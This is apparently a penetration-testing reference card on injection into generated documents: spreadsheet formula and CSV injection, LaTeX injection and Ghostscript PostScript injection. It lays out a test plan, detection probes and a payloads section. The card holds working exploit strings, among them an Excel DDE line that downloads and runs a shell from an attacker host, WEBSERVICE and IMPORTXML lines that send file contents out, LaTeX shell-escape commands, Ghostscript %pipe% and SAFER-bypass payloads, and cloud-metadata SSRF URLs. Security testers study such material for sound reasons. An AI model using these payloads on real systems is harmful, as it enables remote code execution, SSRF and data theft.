# Formula/CSV/Doc/LaTeX/GhostScript Injection

`pentesting-web/formula-csv-doc-latex-ghostscript-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/formula-csv-doc-latex-ghostscript-injection.md)

> Injection into generated documents: spreadsheet formula/CSV injection (DDE RCE, LFI, server-side recalc SSRF, OOB exfil), LaTeX injection (file read/write, RCE, XSS), and Ghostscript PS/EPS/PDF injection (%pipe% RCE, SAFER bypasses).

## Fire when you see (fingerprints)
- Features exporting user input to CSV/XLSX (student records, reports, admin exports) opened in Excel/LibreOffice
- Server-side pipelines that recalculate workbooks: upload/preview/convert/AI document processing
- LaTeX-to-PDF conversion services (pdflatex), math/formula rendering
- PDF thumbnail/preview generation, PDF merge/split/convert, ImageMagick/LibreOffice EPS rendering (Ghostscript delegate)
- Google Sheets import functions exposed
- Document/invoice/report generators accepting user-controlled fields


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* identify a feature that takes user-controlled fields into a generated document — CSV/XLSX export, a server-side workbook recalc (upload/preview/convert/AI), a LaTeX→PDF/math render, or a PDF/EPS thumbnail/preview (Ghostscript delegate) · *expect:* at least one such sink with attacker-controlled input · *→* pass: P1 · fail: class not present, stop.
- [P0.2] controlled test account; proxy on; register a controlled OAST/DNS domain; capture a clean baseline export/render and keep the original file + any server logs.

**P1 · Surface mapping**
- [P1.1] spreadsheet sinks: (a) fields that land in a downloaded CSV/XLSX opened client-side; (b) pipelines that RE-EVALUATE an uploaded workbook server-side (the engine runs, not the user's Excel). One line each.
- [P1.2] document-render sinks: (a) any user field reaching `pdflatex`/math render; (b) Ghostscript delegates — PDF thumbnail/preview, PDF merge/split/convert, ImageMagick/LibreOffice EPS rendering.

**P2 · Detection probes**
- [P2.1] *trigger:* CSV/XLSX export · *do:* inject `=`,`+`,`-`,`@`-prefixed formulas + `=HYPERLINK(...)` into a field, export, open in Excel/LibreOffice · *expect:* value parsed as a formula, not literal text · *→* pass: P4.1 (client branch) · fail: output escaped (leading `'`/quoted) → next.
- [P2.2] *trigger:* server-side recalc · *do:* submit `=WEBSERVICE("https://<OAST>/xlsx-egress")` and trigger the pipeline (see Payloads) · *expect:* an OAST/DNS hit from the SERVER IP → backend evaluates formulas · *→* pass: P3.1 · fail (no callback): confirm it is storage-not-execution before discarding — `unzip -p x.xlsx xl/worksheets/sheet1.xml | grep '<f>'` and check for a NON-empty cached `<v>` + `fullCalcOnLoad` in `<calcPr>` (openpyxl writes `<f>` with empty `<v>` and never calculates) · floor: low volume, OAST you own.
- [P2.3] *trigger:* LaTeX pipeline · *do:* probe `\input{}` + `\write18` (shell-escape) with a benign `\input{/etc/hostname}`-style read; on a LaTeX error, base64-wrap to recover clean output · *expect:* file content rendered into the PDF, or an error naming the interpreter · *→* pass: P3.2.
- [P2.4] *trigger:* Ghostscript delegate · *do:* upload a PS/EPS (headers `%!PS-Adobe-3.0 EPSF-3.0` + `%%BoundingBox:` so LibreOffice will render it) whose only action is an OOB `%pipe%` callback (`nslookup <oast>`); also try it embedded in an office doc · *expect:* an OAST hit, or Ghostscript error text in the response proving the file reached the interpreter · *→* pass: P3.2 · floor: one benign callback.

**P3 · Confirmation**
- [P3.1] *do:* server-recalc — baseline (benign string field, no callback) vs one-changed-variable (`=WEBSERVICE("https://<OAST>/<unique-nonce>")`) · *expect:* ONLY the formula variant calls back carrying the nonce from the server IP → deterministic server-side request primitive · *→* pass: P4.2.
- [P3.2] *do:* interpreter capability — upload RedTeam Pentesting's `print_version.ps` (Ghostscript prints version + `-dSAFER` status onto the page) or run one benign `\input{|"/bin/hostname"}` (LaTeX) · *expect:* the version/SAFER banner on the rendered page, or `hostname` output in the PDF → interpreter code path confirmed · *→* pass: P4.3/P4.4.

**P4 · Exploitation ladder**
- [P4.1] client-formula rung: demonstrate `=HYPERLINK("<oast>","Click")` exfil, or LibreOffice LFI `='file:///etc/passwd'#$passwd.A1` in a controlled viewer · floor: DDE RCE (`=cmd|' /C calc'!A0`) needs DDE-Server-Launch enabled + the user accepting prompts — report it as client-RCE-with-interaction, do NOT overclaim; exercise the prompt chain only on your own machine.
- [P4.2] server-recalc SSRF rung: escalate OAST → `=WEBSERVICE("file:///etc/hostname")` → internal `=WEBSERVICE("http://internal-service:8001/openapi.json")` · *expect:* internal content returned/reflected; `file://` returning `#VALUE!` in MS Excel is an engine fingerprint, not a failure · floor: one internal resource as proof, no scanning sweeps.
- [P4.3] LaTeX rung: file read `\input{/etc/passwd}` / `\lstinputlisting`; if shell-escape is live, ONE benign `\immediate\write18{id}` · *expect:* file content or `id` output in the PDF · floor: single benign command, no persistence (note `--shell-restricted` still leaves `mpost`/`bibtex8` RCE paths).
- [P4.4] Ghostscript RCE rung: `%pipe%id` (prints output to the page when there is no egress), or a version-picked SAFER bypass (`%pipe%id;/../%rom%lib/test` for GS<10.01.2; `uniprint` `%hn` for 9.50–10.03.0; `setpagedevice` device params) · *expect:* command output on the rendered page · floor: one benign command (`id`), then stop.

**P5 · Escalation & chaining**
- [P5.1] server-recalc → full SSRF: pivot to `ssrf-server-side-request-forgery/cloud-ssrf` — cloud metadata (`http://169.254.169.254/...`, but Azure IMDS needs `Metadata: true` which plain WEBSERVICE cannot set → usually only a connection attempt, not creds) and internal-service discovery; ride to ONE demonstrated internal read, then stop.
- [P5.2] interpreter RCE → `imagemagick-security` (EPS/PS/PDF delegate) and a version-matched exploit (ReportLab CVE-2023-33733, Ghostscript `uniprint` CVE-2024-29510, `ghostinthepdf` for PDF-only pipelines); client formula → second-order when an internal user exports+opens the poisoned CSV. Name the pivot condition; stop at benign proof.

**P6 · Validation (8-gate) & evidence**
- [P6.1] per sink capture: baseline file/render vs payload file/render, the OOXML `<f>`/`<v>`/`<calcPr>` evidence, the OAST log with the nonce + source IP (proves server-side eval vs mere storage), raw req/resp, and a rendered-PDF screenshot. Run the 8-gate. Severity = demonstrated ceiling: formula-stored-only is low; server-recalc with egress = SSRF; metadata-reachable-without-creds ≠ full SSRF-to-creds; RCE only if a command actually ran. Formula presence is NOT execution.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (external-data formulas neutralized before recalc, no-egress sandbox, `-dSAFER` effective on the reported version) + evidence ref to this card's `## Live results` and engagement memory; refutations first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** the signal is per sink branch and appears ONLY with the injected formula/markup, not the benign baseline — (server-recalc) a unique-token OOB callback (DNS/HTTP) from the TARGET egress IP carrying the nonce (blind still confirms), distinguishing evaluation from mere storage by correlating OOXML `<f>` + a NON-empty cached `<v>` + `fullCalcOnLoad` in `<calcPr>` (openpyxl writes `<f>` with empty `<v>` and never calculates); (LaTeX/Ghostscript) an OOB callback or a benign read-only output rendered onto the page; (file-read) a benign non-secret file returned verbatim; (client formula) requires the victim to open + accept prompts, so it is NOT a server-side signal.
- **Success shapes:** server-recalc `=WEBSERVICE("https://<OAST>/<nonce>")` callback (`file://`→`#VALUE!` in MS Excel is an engine fingerprint, not a failure; Azure IMDS reachable but `Metadata: true` unsettable via plain `WEBSERVICE` = connection-attempt-only, not creds); LaTeX `\input{|"/bin/hostname"}`→hostname, `\input`/`\lstinputlisting` file read, `\write18` (even under `--shell-restricted` via `mpost`/`bibtex8`); Ghostscript `%pipe%id`→`uid=`/`gid=` on the page, or `print_version.ps` version + `-dSAFER` banner, with version-picked SAFER bypasses — path-normalisation `%pipe%id;/../%rom%lib/test` (GS<10.01.2), `uniprint` `%hn` (9.50–10.03.0), `setpagedevice`/`ijs IjsServer` device params, `ghostinthepdf` (PDF-only). Formula/markup PRESENCE is never execution.
- **Benign proof (floor):** one OOB token from the server IP; ONE benign read-only command output (`hostname`/`id`) or the version/SAFER banner; one non-secret file (`/etc/hostname`); restore the original file/state; the DDE prompt-chain only on your own machine; low volume, OAST you own; stop at the first proof.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor by branch: server-recalc with egress = SSRF (Medium outbound-only → High internal service reached → Critical only with metadata + credential returned); LaTeX/Ghostscript command output or OOB = Critical (RCE); non-secret file read = High/Medium; client formula (HYPERLINK exfil / DDE) = Medium, victim-interaction client-side — do not overclaim as server RCE. Precondition (DDE-Server-Launch + user-accepts-prompts; shell-escape live; SAFER off/bypassable on the reported GS version) recorded separately.
- **Fallback:** clean deterministic oracle (OOB token from the server IP · per-engine read-only output · sentinel-file return).

**Dedup:** per-input · key = each injection sink (host + route-template + the user-controlled field + the generator/engine it reaches: CSV-export · server-recalc · LaTeX · Ghostscript delegate) is its own fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- CSV: inject =, +, -, @ prefixed formulas and =HYPERLINK into exported fields
- Server-side recalc SSRF: =WEBSERVICE("https://<OAST>/xlsx-egress") and inspect OAST/DNS callbacks (formula presence != execution)
- Verify execution not just storage: unzip -p x.xlsx xl/worksheets/sheet1.xml | grep '<f>' and '<v>' and <calcPr> (openpyxl writes <f> with empty cached <v> and never calculates)
- LaTeX: {{}} wrappers aside, probe \input / \write18 availability; LaTeX errors -> use base64 to recover clean output
- Ghostscript: upload PS/EPS whose only action is OOB %pipe% callback (nslookup <oast>), also embedded in office doc; Ghostscript error text in response proves file reached interpreter; upload print_version.ps to read version+SAFER status


## Exploitation
- Excel DDE RCE: =cmd|' /C calc'!A0 ; =cmd|'/C powershell IEX(wget attacker/shell.exe)'!A0 (requires DDE Server Launch enabled + user accepts prompts)
- HYPERLINK exfil: =HYPERLINK("<malicious_link>","Click here")
- LibreOffice Calc LFI/exfil: ='file:///etc/passwd'#$passwd.A1 ; =WEBSERVICE(CONCATENATE("http://attacker/",('file:///etc/passwd'#$passwd.A1)))
- Server-side recalc SSRF ladder: =WEBSERVICE(file:///etc/hostname) / http://169.254.169.254/metadata/... / http://internal-service:8001/openapi.json
- Google Sheets OOB exfil: IMPORTXML/IMPORTFEED/IMPORTHTML/IMAGE with CONCAT to attacker URL
- LaTeX file read: \input{/etc/passwd}, \lstinputlisting, \verbatiminput; file write: \openout; RCE: \immediate\write18{...}, \input{|"/bin/hostname"}, mpost -ini RCE
- Ghostscript %pipe% RCE: /cmd_output (%pipe%id) (r) file def (print output to page when no network)
- Ghostscript device-param RCE: << /OutputDevice /ijs /IjsServer (id) >> setpagedevice


## Escalation
- Formula injection -> client RCE (DDE) or data exfil from victim's machine
- Server-side recalc -> SSRF -> cloud metadata reachability / internal service discovery
- LaTeX injection -> RCE (shell-escape) or file read/write
- Ghostscript injection -> RCE via %pipe% or device params; version-picked SAFER bypass re-enables %pipe%


## Bypasses
- LaTeX --shell-restricted still has RCE paths (mpost, bibtex8); only truly safe config avoids RCE - many allow \write18
- Ghostscript SAFER (-dSAFER default since 9.50) bypasses: path-normalization %pipe%id;/../%rom%lib/test (fixed 10.01.2); uniprint upYMoveCommand format-string %hn clears path_control_active (9.50-10.03.0); setpagedevice device params
- PDF-only pipelines: ghostinthepdf hides PostScript in a PDF font object (GS<9.56.1 PDF interpreter in PostScript)
- Azure IMDS needs Metadata: true header which plain WEBSERVICE cannot set (shows connection attempt only); file:// returns #VALUE! in MS Excel


## Payloads
```
=cmd|' /C calc'!A0
=HYPERLINK("<malicious_link>","Click here")
='file:///etc/passwd'#$passwd.A1
=WEBSERVICE("http://169.254.169.254/metadata/instance?api-version=2021-02-01")
=IMPORTXML(CONCAT("http://attacker/123.txt?v=",CONCATENATE(A2:E2)),"//a/a10")
\immediate\write18{env > output}\input{output} ; \input{|"/bin/hostname"}
\url{javascript:alert(1)} ; \href{javascript:alert(1)}{placeholder}
%!PS /cmd_output (%pipe%id) (r) file def ; << /OutputDevice /ijs /IjsServer (id) >> setpagedevice
```


## Tools
- payloadbox/csv-injection-payloads wordlist
- pdflatex (shell-escape flags)
- Ghostscript print_version.ps (RedTeam Pentesting)
- ghostinthepdf
- unzip + grep (OOXML inspection)


## Notes
- Excel now warns repeatedly on external loads - DDE RCE needs social engineering + DDE Server Launch enabled
- Formula presence is not proof of execution - correlate <f>/<v>/calcPr with converter logs + OAST callbacks
- Server-side defense: neutralize external-data formulas before recalc, run in no-egress sandbox, preserve workbook+formula strings+logs+denied-egress for staged-vs-evaluated distinction
- Ghostscript: PDF is not PostScript; LibreOffice only renders EPS with %!PS-Adobe-3.0 EPSF-3.0 + %%BoundingBox: headers
- CVE-2023-33733 (ReportLab), CVE-2024-29510 (Ghostscript uniprint format string)


## Related
- ssrf-server-side-request-forgery/cloud-ssrf.md
- imagemagick-security.md

